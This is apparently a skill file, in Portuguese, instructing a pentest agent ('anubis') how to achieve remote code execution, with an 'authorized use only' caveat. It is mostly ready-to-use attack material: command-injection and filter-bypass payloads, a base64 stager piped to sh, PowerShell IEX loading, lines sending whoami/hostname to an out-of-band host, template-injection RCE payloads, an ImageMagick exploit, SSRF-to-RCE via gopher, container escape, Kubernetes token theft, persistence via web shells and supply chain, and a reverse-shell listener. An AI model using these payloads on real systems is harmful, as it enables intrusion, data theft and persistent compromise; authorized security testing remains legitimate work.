---
name: rce
description: Caminhos para execucao remota de codigo - injecao de comando, desserializacao, injecao de template e avaliacao dinamica - via oraculos discretos e portaveis, escalando a shell so quando necessario
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# RCE

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Em qualquer ponto onde o input alcanca uma primitiva de execucao: wrapper de comando do SO, avaliador dinamico, template engine, desserializador, pipeline de midia ou ferramental de build. RCE e uma propriedade da fronteira de execucao; o trabalho e achar o sink, estabelecer um oraculo discreto e so escalar ate controle duravel ate onde for preciso.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox ativo; proxy de evidencia de pe quando houver trafego HTTP.
- Perfil de ruido e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Primeiro o oraculo, depois o controle. Prefira confirmar execucao de forma silenciosa (callback OAST, delay curto condicionado, diff deterministico de saida) antes de tentar shell. So encadeie ate reverse shell quando leitura seletiva e um unico comando direcionado nao bastarem - e nunca deixe shell persistente quando um comando prova o ponto.

### Onde procurar o sink

Execucao de comando via wrappers (shell, utilitarios, CLIs); avaliacao dinamica (template engine, expression language, `eval`/`vm`); desserializacao insegura e cadeias de gadget; pipelines de midia e documento (ImageMagick, Ghostscript, ExifTool, LaTeX, ffmpeg); SSRF que alcanca servico interno com primitiva de execucao (FastCGI, Redis); e a borda de container quando a RCE na app abre caminho para node/cluster.

### Oraculos

**Tempo.** Unix: `;sleep 1`, `` `sleep 1` ``, `|| sleep 1`, sempre condicionado a um subcomando curto para reduzir ruido. Windows: `& timeout /t 2 &`, `ping -n 2 127.0.0.1`, PowerShell `Start-Sleep -s 2`.

**OAST.** Rode `interactsh-client -v` no sandbox para cunhar um dominio `*.oast.fun` unico e substitua `attacker.tld` por ele. Cada hit DNS/HTTP aparece no stdout em tempo real.
```bash
nslookup $(whoami).xyz.oast.fun
curl https://xyz.oast.fun/$(hostname)
```

**Saida direta.** `;id;uname -a;whoami`, ou codificada `;(id;hostname)|base64`.

### Injecao de comando

Delimitadores Unix: `; | || & && `cmd` $(cmd) ${IFS}` mais quebra de linha e tab; Windows: `& | || ^`. Alem de encadear comando, injete argumentos na CLI (`--output=/tmp/x`, `--config=`) e saia de segmentos entre aspas alternando aspas e escape. Force caminho absoluto (`/usr/bin/id`) em vez de confiar no PATH, caia em builtins ou ferramentas alternativas quando `id` for filtrado (`printf`, `getent`), e use `sh -c`/`cmd /c` para alcancar o shell.

Para furar filtro: whitespace via `${IFS}`, `$'\t'`, `<`; token splitting (`w'h'o'a'm'i`); montagem por variavel (`a=i;b=d; $a$b`); stager base64 (`echo payload | base64 -d | sh`); e em PowerShell `IEX([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(...)))`.

### Injecao de template

Faca fingerprint da engine (Jinja2, Twig, Blade, Freemarker, Velocity, Thymeleaf, EJS, Handlebars, Pug) antes de escolher a cadeia. Sondas minimas:
```
Jinja2: {{7*7}} -> {{cycler.__init__.__globals__['os'].popen('id').read()}}
Twig: {{7*7}} -> {{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}
Freemarker: ${7*7} -> <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
EJS: <%= global.process.mainModule.require('child_process').execSync('id') %>
```
A skill de ssti cobre as cadeias por engine em detalhe.

### Desserializacao e expression language

- **Java:** cadeias de gadget (CommonsCollections/BeanUtils/Spring) com ysoserial; cadeias JNDI/LDAP estilo Log4Shell quando os lookups sao alcancaveis.
- **.NET:** BinaryFormatter/DataContractSerializer; ViewState sem MAC.
- **PHP:** `unserialize()` e metadata de PHAR; gadget autoloaded em frameworks e plugins.
- **Python/Ruby:** pickle, `yaml.load`/`unsafe_load`, Marshal; auto-desserializacao em filas e caches.
- **Expression languages:** OGNL/SpEL/MVEL/EL chegando a `Runtime`/`ProcessBuilder`/`exec`.

### Pipelines de midia e documento

ImageMagick/GraphicsMagick (teste os vetores legados mesmo com policy.xml):
```
push graphic-context
fill 'url(https://x.tld/a"|id>/tmp/o")'
pop graphic-context
```
Ghostscript aceita PostScript em PDF/PS com operador de arquivo `%pipe%id`. ExifTool pode invocar ferramenta externa por metadata forjada. LaTeX executa via `\write18`/`--shell-escape` e piping de `\input`. ffmpeg abusa de concat/protocolo conforme as flags de compilacao.

### SSRF ate RCE

FastCGI: `gopher://` para o php-fpm montando records FPM que invocam `system`/`exec`. Redis: `gopher://` para escrever cron, `authorized_keys` ou webroot, ou carregar modulo quando permitido. Interfaces admin internas: script console do Jenkins, Spark UI, kernel Jupyter.

### Container e Kubernetes

Com RCE na app, inspecione `/.dockerenv`, `/proc/1/cgroup`, enumere mounts e capabilities (`capsh --print`). Abusos: `docker.sock` montado, `hostPath`, container privilegiado, escrita em `/proc/sys/kernel/core_pattern`. No Kubernetes, roube o token em `/var/run/secrets/kubernetes.io/serviceaccount`, consulte a API por pods/secrets, fale com o kubelet em 10250/10255 e escale via pod privilegiado, `hostPath` ou daemonset.

### Bypass

Diferencas de encoding (URL, Unicode, comentario, caixa mista), request smuggling para atingir parser alternativo, binarios alternativos e caminho absoluto (busybox, sh, env), variacao Windows (PowerShell vs CMD) e bypass de constrained language mode.

### Pos-exploracao

Escalada: `sudo -l`, binarios SUID, capabilities (`getcap -r / 2>/dev/null`). Persistencia: cron/systemd/user, web shell atras de auth, hook de plugin, supply chain em CI/CD. Lateral: chave SSH, credencial de metadata de cloud, token de servico interno.

### Ferramental

Listener de reverse shell: `ncat -lvnp 4444` no sandbox (`ncat` e a variante de netcat da imagem). Combine com payload de shell one-shot somente quando OAST e leitura seletiva nao bastarem.

### Validacao

1. Oraculo minimo e confiavel (DNS/HTTP/tempo) provando execucao.
2. Contexto do comando (uid, gid, cwd, env) e saida controlada.
3. Persistencia ou file write sob as restricoes da app.
4. Em container, tentativa de travessia de fronteira (arquivo do host, API kube) e se funciona.
5. PoCs minimas e reproduziveis entre execucoes e transportes.

### Falsos positivos

- So crash ou timeout, sem comportamento controlado.
- Execucao filtrada de um subconjunto fixo de comandos, sem argumento controlado.
- Interpretador em sandbox numa VM restrita, sem IO nem spawn de processo.
- Saida simulada que nao vem de comando executado.

### Impacto

Controle remoto do sistema sob o usuario da app, com possivel escalada a root; roubo de dado, comprometimento de chave de assinatura, insercao em supply chain, movimento lateral; e comprometimento de cluster quando somado a config errada de container/Kubernetes.

## Evidência a capturar
- Requisicao e resposta HTTP verbatim (par request/response do proxy),
- PoC minimo executavel e os passos exatos de reproducao,
- Resultado observado que prova o impacto (dado vazado, execucao, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificacao OWASP e evidencia vinculada.
